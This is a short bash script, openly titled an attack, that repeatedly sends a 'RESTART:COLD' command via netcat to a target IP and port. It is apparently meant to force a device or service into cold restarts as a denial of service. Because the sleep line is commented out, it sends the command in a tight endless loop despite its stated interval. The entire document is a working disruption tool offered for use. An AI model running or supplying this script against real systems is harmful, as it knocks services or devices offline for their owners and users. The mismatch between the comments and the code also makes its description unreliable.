#!/bin/bash
#
# Usage: ./attack_script.sh <TARGET_IP> <PORT> <INTERVAL_SECONDS>
# Example: ./attack_script.sh 10.0.0.7 9999 10
#
# This script continuously sends only RESTART:COLD commands to the target host
# at the specified interval. We use -w 1 (or -q 1) so nc closes right after sending.

if [ "$#" -ne 3 ]; then
    echo "Usage: $0 <TARGET_IP> <PORT> <INTERVAL_SECONDS>"
    exit 1
fi

TARGET="$1"
PORT="$2"
INTERVAL="$3"

echo "Starting continuous ColdRestart attack targeting ${TARGET} on port ${PORT} with interval ${INTERVAL} seconds..."

while true; do
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] Sending RESTART:COLD command to ${TARGET}..."
    # Add -w 1 or -q 1 depending on your netcat version
    echo "RESTART:COLD" | nc -w 1 ${TARGET} ${PORT}
    
    echo "Waiting ${INTERVAL} seconds before sending next ColdRestart command..."
    #sleep ${INTERVAL}
done
